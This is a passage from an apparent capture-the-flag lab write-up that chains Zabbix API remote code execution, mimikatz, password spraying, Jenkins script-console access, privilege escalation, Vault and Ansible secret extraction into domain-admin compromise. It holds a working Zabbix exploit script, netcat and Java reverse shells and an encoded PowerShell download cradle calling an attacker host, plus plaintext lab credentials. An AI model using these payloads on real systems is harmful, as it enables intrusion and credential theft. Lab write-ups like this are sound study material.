  5               "actionid": "9",
  6               "name": "Trigger action9999",
  7               "eventsource": "0",
  8               "status": "0",
  9               "esc_period": "60",
 10               "def_shortdata": "",
 11               "def_longdata": "",
 12               "recovery_msg": "0",
 13               "r_shortdata": "",
 14               "r_longdata": ""
 15         },
 16         {
 17               "actionid": "13",
 18               "name": "mez0 shell",
 19               "eventsource": "0",
 20               "status": "0",
 21               "esc_period": "60",
 22               "def_shortdata": "",
 23               "def_longdata": "",
 24               "recovery_msg": "0",
 25               "r_shortdata": "",
 26               "r_longdata": ""
 27         }],
 28         "id": 1
 29   }




However it doesnt trigger. Looking into the hosts, theyre both disabled:


 1    proxychains curl -s http://10.9.10.16/zabbix/api_jsonrpc.php -H "Content-
      Type: application/json-rpc" -d '{"jsonrpc":"2.0",
      "method":"host.get","params":{},"auth":"f51a2b00ecc5539e731482d6facce321",
      "id":1}'




  1   {
  2       "jsonrpc": "2.0",
  3       "result": [
  4         {
  5             "hostid": "10106",
  6             "proxy_hostid": "0",
  7             "host": "D3WKT001",
  8             "status": "0",
  9             "disable_until": "0",
 10             "error": "",
 11             "available": "1",
 12             "errors_from": "0",
 13             "lastaccess": "0",
 14             "ipmi_authtype": "0",

## Page 99

15       "ipmi_privilege": "2",
16       "ipmi_username": "",
17       "ipmi_password": "",
18       "ipmi_disable_until": "0",
19       "ipmi_available": "0",
20       "snmp_disable_until": "0",
21       "snmp_available": "0",
22       "maintenanceid": "0",
23       "maintenance_status": "0",
24       "maintenance_type": "0",
25       "maintenance_from": "0",
26       "ipmi_errors_from": "0",
27       "snmp_errors_from": "0",
28       "ipmi_error": "",
29       "snmp_error": "",
30       "jmx_disable_until": "0",
31       "jmx_available": "0",
32       "jmx_errors_from": "0",
33       "jmx_error": "",
34       "name": "D3WKT001",
35       "flags": "0",
36       "templateid": "0",
37       "description": "",
38       "tls_connect": "1",
39       "tls_accept": "1",
40       "tls_issuer": "",
41       "tls_subject": "",
42       "tls_psk_identity": "",
43       "tls_psk": ""
44   },
45   {
46       "hostid": "10107",
47       "proxy_hostid": "0",
48       "host": "COREWKT002",
49       "status": "0",
50       "disable_until": "0",
51       "error": "",
52       "available": "1",
53       "errors_from": "0",
54       "lastaccess": "0",
55       "ipmi_authtype": "0",
56       "ipmi_privilege": "2",
57       "ipmi_username": "",
58       "ipmi_password": "",
59       "ipmi_disable_until": "0",
60       "ipmi_available": "0",
61       "snmp_disable_until": "0",
62       "snmp_available": "0",
63       "maintenanceid": "0",
64       "maintenance_status": "0",
65       "maintenance_type": "0",
66       "maintenance_from": "0",

## Page 100

67                "ipmi_errors_from": "0",
 68                "snmp_errors_from": "0",
 69                "ipmi_error": "",
 70                "snmp_error": "",
 71                "jmx_disable_until": "0",
 72                "jmx_available": "0",
 73                "jmx_errors_from": "0",
 74                "jmx_error": "",
 75                "name": "COREWKT002",
 76                "flags": "0",
 77                "templateid": "0",
 78                "description": "",
 79                "tls_connect": "1",
 80                "tls_accept": "1",
 81                "tls_issuer": "",
 82                "tls_subject": "",
 83                "tls_psk_identity": "",
 84                "tls_psk": ""
 85            }
 86          ],
 87          "id": 1
 88      }




"available"         is set to 1 , which means disabled:



     “
     Enable host monitoring, i.e. set its status to 0.




If I try to update it, I dont get errors, but it doesnt update:


 1       proxychains curl -s http://10.9.10.16/zabbix/api_jsonrpc.php -H "Content-
         Type: application/json-rpc" -d '{"jsonrpc": "2.0","method":
         "host.update","params": {"hostid": "10106","status": 0},"auth":
         "f51a2b00ecc5539e731482d6facce321","id": 1}'




 1       {
 2            "jsonrpc": "2.0",
 3            "result":
 4            {
 5                  "hostids": ["10106"]
 6            },
 7            "id": 1
 8       }

## Page 101

Checking the host:


 1    proxychains curl -s http://10.9.10.16/zabbix/api_jsonrpc.php -H "Content-
      Type: application/json-rpc" -d '{"jsonrpc":"2.0",
      "method":"host.get","params":{"output":"extend","filter":
      {"hostid":"10106"}},"auth":"f51a2b00ecc5539e731482d6facce321", "id":1}'




  1   {
  2       "jsonrpc": "2.0",
  3       "result": [
  4         {
  5             "hostid": "10106",
  6             "proxy_hostid": "0",
  7             "host": "D3WKT001",
  8             "status": "0",
  9             "disable_until": "0",
 10             "error": "",
 11             "available": "1",
 12             "errors_from": "0",
 13             "lastaccess": "0",
 14             "ipmi_authtype": "0",
 15             "ipmi_privilege": "2",
 16             "ipmi_username": "",
 17             "ipmi_password": "",
 18             "ipmi_disable_until": "0",
 19             "ipmi_available": "0",
 20             "snmp_disable_until": "0",
 21             "snmp_available": "0",
 22             "maintenanceid": "0",
 23             "maintenance_status": "0",
 24             "maintenance_type": "0",
 25             "maintenance_from": "0",
 26             "ipmi_errors_from": "0",
 27             "snmp_errors_from": "0",
 28             "ipmi_error": "",
 29             "snmp_error": "",
 30             "jmx_disable_until": "0",
 31             "jmx_available": "0",
 32             "jmx_errors_from": "0",
 33             "jmx_error": "",
 34             "name": "D3WKT001",
 35             "flags": "0",
 36             "templateid": "0",
 37             "description": "",
 38             "tls_connect": "1",
 39             "tls_accept": "1",
 40             "tls_issuer": "",
 41             "tls_subject": "",
 42             "tls_psk_identity": "",

## Page 102

43                 "tls_psk": ""
 44             }
 45           ],
 46           "id": 1
 47       }




"available"          is still 1 .

Checking if the host is writable :


 1        proxychains curl -s http://10.9.10.16/zabbix/api_jsonrpc.php -H "Content-
          Type: application/json-rpc" -d '{"jsonrpc": "2.0","method":
          "host.iswritable","params": ["10106"],"auth":
          "f51a2b00ecc5539e731482d6facce321","id": 1}'




 1        {
 2             "jsonrpc": "2.0",
 3             "result": true,
 4             "id": 1
 5        }




RCE

After a lot of hassle, I got RCE via my script:


 1        python3 zabbix2.py 'powershell.exe -c invoke-webrequest -uri
          http://10.10.14.10:443/nc64.exe -outfile c:\windows\tasks\nc64.exe'
 2        python3 zabbix2.py 'c:\windows\tasks\nc64.exe -nv 10.10.14.10 80 -e cmd.exe'




As soon as this pops, I dropped a Cobalt payload to get a beacon. The script:


      1       #!/usr/bin/python3
      2
      3       import requests
      4       import json
      5       import string
      6       import argparse
      7       from time import sleep
      8       from random import randint, choice
      9       from tqdm import tqdm
     10
     11       parser = argparse.ArgumentParser()

## Page 103

12   parser.add_argument('cmd', metavar="type",help="Command to run")
13   args = parser.parse_args()
14
15   username = 'zabapi'
16   password = 'Zabbix'
17   headers = {'Content-Type': 'application/json-rpc'}
18   url = 'http://10.9.10.16/zabbix/api_jsonrpc.php'
19   proxies = {'http': 'socks4://127.0.0.1:13004', 'https':
     'socks4://127.0.0.1:13004'}
20
21   def random_string():
22       return ''.join(choice(string.ascii_uppercase + string.digits) for _ in
     range(12))
23
24   def get_token():
25       auth_data = {
26           "jsonrpc": "2.0",
27           "method": "user.login",
28           "params": {
29                   "user": username,
30                   "password": password,
31              },
32           "id": 1,
33           "auth": None
34       }
35
36       try:
37           auth_request = requests.post(url, data=json.dumps(auth_data),
     headers=headers, proxies=proxies)
38       except Exception as e:
39           print('[!] Received an error whilst grabbing an auth token: ', e)
40           quit()
41
42       if auth_request.status_code != 200:
43           print('[-] Failed to authenticate :(')
44           quit()
45
46       auth = auth_request.json()
47       try:
48           token = auth['result']
49       except Exception as e:
50           print('[!] Received an error whilst extracting the token')
51           quit()
52       print('[+] Got an authentication token: ' + token)
53       return token
54
55   def item():
56       item_name = random_string()
57       token = get_token()
58       delay = '60'
59
60       add_item = {

## Page 104

61        "jsonrpc": "2.0",
62        "method": "item.create",
63        "params":
64        {
65             "name": item_name,
66             "key_": f"system.run[\"{args.cmd}\"]",
67             "hostid": "10106",
68             "type": 0,
69             "value_type": 3,
70             "interfaceid": 2,
71             "delay": delay
72        },
73        "auth": token,
74        "id": 1
75    }
76
77        print('[+] payload is: ',add_item)
78
79        add_item_response = requests.post(url, data=json.dumps(add_item),
      headers=headers, proxies=proxies)
80
81        add_item_json = add_item_response.json()
82
83        if 'error' in add_item_json.keys():
84             print('[!] Received an error:', add_item_json['error']['data'])
85             exit()
86
87        try:
88             itemid = add_item_json['result']['itemids'][0]
89             print('[+] Got itemid: ',itemid)
90        except Exception as e:
91             print(e)
92             quit()
93
94        s = 15
95        print(f'[!] Sleeping for the {s} seconds...')
96        for i in tqdm(range(s)):
97             sleep(3)
98
99        print('[!] Hopefully it triggered, deleting the item...')
100
101       delete_item = {
102       "jsonrpc": "2.0",
103       "method": "item.delete",
104       "params": [itemid],
105       "auth": token,
106       "id": 1
107       }
108
109       delete_item_response = requests.post(url, data=json.dumps(delete_item),
      headers=headers, proxies=proxies)
110

## Page 105

111            delete_item_json = delete_item_response.json()
 112
 113            print('[!] Got response from delete: ', delete_item_json)
 114
 115     def main():
 116            print(f'[!] Authenticating as {username}:{password}')
 117            print('[!] Using these proxies: ' + str(proxies.values()))
 118            item()
 119
 120     main()




New flag:


 1     Cyb3rN3t1C5{M0n!t0r_t00l_RC3}




In mimikatz.exe :



 1     Secret    : DefaultPassword
 2     cur/text: ohD6ubo5ie




Spraying this:


 1     .\SMBSpray.exe d3v.local ohD6ubo5ie .\d3v-users.txt
 2     Spraying the d3v.local Domain with 205 users!
 3     [+] JAMES.PECK@D3V.LOCAL:ohD6ubo5ie is valid!




Based on the next flag, its Jenkins:


 1     Ask jeeves?




 Jenkins


I'm not sure who mentioned it, but I know the next step is to add a cert to
Windows, same as before. So, add hosts:

## Page 106

1       10.10.110.12     jenkins.cyber.local
 2       10.10.110.11     certenroll.cyber.local
 3       10.10.110.12     mail.cyber.local
 4       10.10.110.12     adfs.cyber.local




This can all be found on drupal:



     “
     Jenkins: https://jenkins.cyber.local (Public IP: 10.10.110.12. Only DevOPS
     can authenticate to this portal) Have a wonderful day




Next, import the two certs.

Add this to the enrollment:


 1       https://certenroll.cyber.local/ADPolicyProvider_CEP_UsernamePassword/service.
         svc/CEP




Validate with:


 1       d3v\james.peck
 2       ohD6ubo5ie




Request a User Cert and browse to: https://jenkins.cyber.local

Once on Jenkins, shell is easy:


 1       String host="10.10.14.10";
 2       int port=80;
 3       String cmd="cmd.exe";
 4       Process p=new ProcessBuilder(cmd).redirectErrorStream(true).start();Socket
         s=new Socket(host,port);InputStream
         pi=p.getInputStream(),pe=p.getErrorStream(),
         si=s.getInputStream();OutputStream
         po=p.getOutputStream(),so=s.getOutputStream();while(!s.isClosed())
         {while(pi.available()>0)so.write(pi.read());while(pe.available()>0)so.write(p
         e.read());while(si.available()>0)po.write(si.read());so.flush();po.flush();Th
         read.sleep(50);try {p.exitValue();break;}catch (Exception e)
         {}};p.destroy();s.close();

## Page 107

This is at http://jenkins.cyber.local/script .

From there, the usual:


 1    powershell.exe -nop -encodedcommand
      SQBFAFgAIAAoACgAbgBlAHcALQBvAGIAagBlAGMAdAAgAG4AZQB0AC4AdwBlAGIAYwBsAGkAZQBuA
      HQAKQAuAGQAbwB3AG4AbABvAGEAZABzAHQAcgBpAG4AZwAoACcAaAB0AHQAcAA6AC8ALwAxADAALg
      AxADAALgAxADQALgAxADAAOgA0ADQAMwAvAGEAbQBzAGkALgBwAHMAMQAnACkAKQA=




Rooting D3WEBJW

  1     C:\Windows\Tasks>.\rotten.exe -run_process .\artifact.exe
  2     .\rotten.exe -run_process .\artifact.exe
  3     Starting DCERPC NTLM Relay...
  4     GOT TYPE1 MESSAGE TOKEN-RELAY!
  5     GOT TYPE2 MESSAGE (CHALLENGE) from RPCs
  6     GOT TYPE3 MESSAGE (AUTH) TOKEN-RELAY
  7     You are now: SYSTEM
  8     Executed:.\artifact.exe
  9     Process Created Successfully
 10
 11     C:\Windows\Tasks>




Easy.

Another flag:


 1    Cyb3rN3t1C5{J3nk!n$_$AML}




 Three left!


The next flag:


 1      Ask and you shall receive




Notes:


  1      Directory of c:\notes
  2

## Page 108

3   01/07/2020   12:11 PM        <DIR>         .
  4   01/07/2020   12:11 PM        <DIR>         ..
  5   01/07/2020   08:53 AM                  280 ansible_aes.key
  6   01/07/2020   08:53 AM                  278 ansible_passwd.txt
  7   02/10/2020   06:36 PM                  351 Dev_Notes.txt
  8                     3 File(s)             909 bytes
  9                     2 Dir(s)    73,800,298,496 bytes free
 10
 11   c:\notes>type ansible_passwd.txt
 12   type ansible_passwd.txt
 13   76492d1116743f0423413b16050a5345MgB8AEwAbgBiADIAaQBCAEIAMgBTADkARQBVAEsASwBh
      AFkAcQBpAHIAawBLAGcAPQA9AHwAYQBjAGIAMQA5ADQANAA2AGIAMABhADEANgAwAGUAMgBhADUA
      MwBkADYANQA4ADQAYwBmADkAZAA3AGQAMQAyADAANQAxADQAMwAwADcAOQBjADYAZQAyADEAYgBl
      ADUAOQA3ADgAMgAyAGUAYwA0ADgAMwA4AGEAYwA1AGMAZgA=
 14
 15   c:\notes>type Dev_Notes.txt
 16   type Dev_Notes.txt
 17   1. Configure Hashoicorp Vault with username and password authentication
      (done)
 18   2. Store ansible playbook secret key into Hashicorp Vault       (done)
 19   3. Figure out how to communicate with vault.cyber.local API using the AES
      and passwd with username ansible
 20   3a. Extract ansible playbook secret via API and decrypt ansible playbooks on
      ansible.cyber.local
 21   c:\notes>




This can be decoded into:


 1    $encrytedFlag =
      '76492d1116743f0423413b16050a5345MgB8AEwAbgBiADIAaQBCAEIAMgBTADkARQBVAEsASwBh
      AFkAcQBpAHIAawBLAGcAPQA9AHwAYQBjAGIAMQA5ADQANAA2AGIAMABhADEANgAwAGUAMgBhADUAM
      wBkADYANQA4ADQAYwBmADkAZAA3AGQAMQAyADAANQAxADQAMwAwADcAOQBjADYAZQAyADEAYgBlAD
      UAOQA3ADgAMgAyAGUAYwA0ADgAMwA4AGEAYwA1AGMAZgA='
 2    $key =
      (49,222,253,86,26,137,92,43,29,200,17,203,88,97,39,38,60,119,46,44,219,179,13
      ,194,191,199,78,10,4,40,87,159)
 3    $SecureFlag = ConvertTo-SecureString -String $encrytedFlag -Key $key
 4    [Runtime.InteropServices.Marshal]::PtrToStringAuto([Runtime.InteropServices.M
      arshal]::SecureStringToBSTR($SecureFlag))




To give a password:


 1    6daDjIU0UqEdvGI

## Page 109

The notes say to figure out how to talk to vault.cyber.local , which when pinged
is 10.9.30.13 .



vault.cyber.local

As per this:


 1    1. Configure Hashoicorp Vault with username and password authentication
      (done)




Creds need to be found for vault , it can be accessed like so:


 1    proxychains ./vault login




It also says:


 1    3. Figure out how to communicate with vault.cyber.local API using the AES and
      passwd with username ansible




vault    has these options:


  1      -ca-cert=<string>
  2             Path on the local disk to a single PEM-encoded CA certificate to
        verify
  3             the Vault server's SSL certificate. This takes precedence over -ca-
        path.
  4             This can also be specified via the VAULT_CACERT environment variable.
  5
  6      -ca-path=<string>
  7             Path on the local disk to a directory of PEM-encoded CA certificates
        to
  8             verify the Vault server's SSL certificate. This can also be specified
  9             via the VAULT_CAPATH environment variable.
 10
 11      -client-cert=<string>
 12             Path on the local disk to a single PEM-encoded CA certificate to use
 13             for TLS authentication to the Vault server. If this flag is specified,
 14             -client-key is also required. This can also be specified via the
 15             VAULT_CLIENT_CERT environment variable.
 16

## Page 110

17       -client-key=<string>
 18             Path on the local disk to a single PEM-encoded private key matching
      the
 19             client certificate from -client-cert. This can also be specified via
      the
 20             VAULT_CLIENT_KEY environment variable.




Username auth:


 1    proxychains ./vault login -method=userpass username=my-username -
      address="http://10.9.30.13:8200"




The binary is crap, curl is better.

To get a token:


 1    proxychains curl --request POST --data '{"password": "6daDjIU0UqEdvGI"}'
      http://10.9.30.13:8200/v1/auth/userpass/login/ansible




  1   {
  2         "request_id": "865c09e9-3ec7-4667-7a0c-ffa3ea37c266",
  3         "lease_id": "",
  4         "renewable": false,
  5         "lease_duration": 0,
  6         "data": null,
  7         "wrap_info": null,
  8         "warnings": null,
  9         "auth":
 10         {
 11              "client_token": "s.djXxAg61B1QTcv7TL42zZmgs",
 12              "accessor": "QwzNYlMxO0k2R9gkfIHeQIqu",
 13              "policies": ["ansible", "default"],
 14              "token_policies": ["ansible", "default"],
 15              "metadata":
 16              {
 17                   "username": "ansible"
 18              },
 19              "lease_duration": 1800,
 20              "renewable": true,
 21              "entity_id": "99a5f474-d2c2-9130-f989-b2f3a062d6c8",
 22              "token_type": "service",
 23              "orphan": true
 24         }
 25   }

## Page 111

As per the documentation:



     “
     the application would first authenticate to Vault which would return a Vault
     API token. The application would use that token for future communication
     with Vault.




Then:


 1       proxychains curl -H "X-Vault-Token: s.djXxAg61B1QTcv7TL42zZmgs" -X GET
         http://10.9.30.13:8200/v1/secret?help=1




This api is not working with curl. I'll use the client. To do this, I'll upload chisel.


vault binary

Start the server on Ubuntu:


 1       /pentest/inf/chisel/chisel_1.4.0_linux_amd64 server -p 80 --reverse




Then, from Cobalt:


 1       shell .\chisel_1.4.0_windows_amd64.exe client 10.10.14.10:80
         R:8200:127.0.0.1:8200




I also did this:


 1       netsh interface portproxy add v4tov4 listenaddress=127.0.0.1 listenport=8200
         connectaddress=10.9.30.13 connectport=8200




127.0.0.1:8200      goes through chisel, then looks up 8200 on the jenkins box,
which is then pushed to vault. With that, export VAULT_ADDR :

## Page 112

1      export VAULT_ADDR=http://127.0.0.1:8200




Login:


  1      ./vault login -method=userpass username=ansible
  2
  3      Password (will be hidden):
  4      Success! You are now authenticated. The token information displayed below
  5      is already stored in the token helper. You do NOT need to run "vault login"
  6      again. Future Vault requests will automatically use this token.
  7
  8      Key                    Value
  9      ---                    -----
 10      token                  s.bVD13NwqonrtNBl8EmEzTbeo
 11      token_accessor         t3cFtQOSKkEgXkfWih4zN1J5
 12      token_duration         30m
 13      token_renewable        true
 14      token_policies         ["ansible" "default"]
 15      identity_policies      []
 16      policies               ["ansible" "default"]
 17      token_meta_username    ansible




List:


 1       ./vault kv list secret/


 2      Keys
 3      ----
 4      Cybernetics-Flag
 5      ansible-secret




Flag:

## Page 113

1   ./vault kv get    secret/Cybernetics-Flag/
  2   ====== Metadata ======
  3   Key               Value
  4   ---               -----
  5   created_time      2020-02-17T15:10:56.2516873Z
  6   deletion_time     n/a
  7   destroyed         false
  8   version           1
  9
 10   ==== Data ====
 11   Key       Value
 12   ---       -----
 13   flag      Cyb3rN3t1C5{V@ult_AP!}




And the ansible data:


  1   ./vault kv get secret/ansible-secret
  2   ====== Metadata ======
  3   Key               Value
  4   ---               -----
  5   created_time      2020-01-04T03:29:24.3053968Z
  6   deletion_time     n/a
  7   destroyed         false
  8   version           1
  9
 10   ========== Data ==========
 11   Key                     Value
 12   ---                     -----
 13   playbook-password       aXYxQqxIWldJHX5sJVrCzVEkdQmP33




 Ansible


The note says:


 1    3a. Extract ansible playbook secret via API and decrypt ansible playbooks on
      ansible.cyber.local




The IP:

## Page 114

1    Pinging ansible.cyber.local [10.9.30.11] with 32 bytes of data:
 2    Reply from 10.9.30.11: bytes=32 time<1ms TTL=64
 3    Reply from 10.9.30.11: bytes=32 time<1ms TTL=64
 4    Reply from 10.9.30.11: bytes=32 time=31ms TTL=64
 5    Reply from 10.9.30.11: bytes=32 time<1ms TTL=64




Its possible to ssh to this host, however creds were required. These were found
on the Jenkins server:


 1    D3V\James.Weeks
 2    xuu8ZivauM




Session:


 1    D3V\james.weeks@d3webal:~$ whoami; hostname
 2    D3V\james.weeks
 3    d3webal




Then cat the d3v.yml file:


 1    cat /Ansible/group_vars/d3v.yml




This reveals:


  1   ---
  2   #winrm options
  3   ansible_user: Administrator@D3V.LOCAL
  4   ansible_password: !vault |
  5                $ANSIBLE_VAULT;1.1;AES256
  6
      6336363537343138616361663666613933626633616562373331643732643230373239353534
      6666
  7
      6437356362333338333331396438333933613036313732630a61323866646638343434396661
      3065
  8
      3633333630666366653764636231636637613163356664396134303237306361386133326363
      6661

## Page 115

9
      6231386131643236310a33663332353362363033663739653838313761653264343261343232
      3964
 10              6362
 11   ansible_connection: winrm
 12   ansible_port: 5985
 13   ansible_winrm_transport: kerberos
 14   ansible_winrm_operation_timeout_sec: 2700
 15   ansible_winrm_read_timeout_sec: 2800




This can be decrypted with:


 1    echo '$ANSIBLE_VAULT;1.1;AES256
 2    63363635373431386163616636666139336266336165623733316437326432303732393535346
      666
 3    6437356362333338333331396438333933613036313732630a613238666466383434343966613
      065
 4    36333336306663666537646362316366376131633566643961343032373063613861333263636
      661
 5    6231386131643236310a336633323533623630336637396538383137616532643432613432323
      964
 6    6362' |   ansible-vault decrypt && echo




Then, enter the password ( aXYxQqxIWldJHX5sJVrCzVEkdQmP33 ):



 1    Cyb3rN3t1C5{An$!bl3_3ncrypt!0n}
 2    Decryption successful




And then same again with the one in /Ansible :


 1    echo '$ANSIBLE_VAULT;1.1;AES256
 2    34353338366166613363376436626430343234646439363237363632356336613033623038386
      362
 3    3437653632343832306637656231646564616265656264350a306530646631333261623461396
      135
 4    64636361316237313334373865303933393165313737633830656262353632633432343761363
      966
 5    3466363632393034640a393730643534326461363434336461303231623035376564316430396
      134
 6    36393231313763663034303631323165313638396566623534663365303666363639346464376
      661
 7    6239633436633765363634393132646534643762326633396539' |   ansible-vault
      decrypt && echo

## Page 116

This then becomes:


 1    Decryption successful
 2    i@V@36hbW




The decryption is taken from here: https://stackoverflow.com/questions/43467180/
how-to-decrypt-string-with-ansible-vault-2-3-0

Now, to finish off, get a session:


 1    $username = "d3v\administrator"
 2    $password = "i@V@36hbW"
 3    $securePassword = ConvertTo-SecureString $password -AsPlainText -Force
 4    $credential = New-Object System.Management.Automation.PSCredential $username,
      $securePassword
 5    $session = new-pssession d3dc.d3v.local -credential $credential
 6    Invoke-Command $session -ScriptBlock {powershell.exe -nop -encodedcommand
      SQBFAFgAIAAoACgAbgBlAHcALQBvAGIAagBlAGMAdAAgAG4AZQB0AC4AdwBlAGIAYwBsAGkAZQBuA
      HQAKQAuAGQAbwB3AG4AbABvAGEAZABzAHQAcgBpAG4AZwAoACcAaAB0AHQAcAA6AC8ALwAxADAALg
      AxADAALgAxADQALgAxADAAOgA0ADQAMwAvAGEAbQBzAGkALgBwAHMAMQAnACkAKQA=}




And its done:


 1    d3v\administrator




Last flag:


 1    Cyb3rN3t1C5{C0r3_M3ltd0wn}




#Cyb3rN3t1C5{EF$_3ncrypt3!0n} = "Dreams feel real while we're in them"

Found by catting Robert Lanza's OVPN file
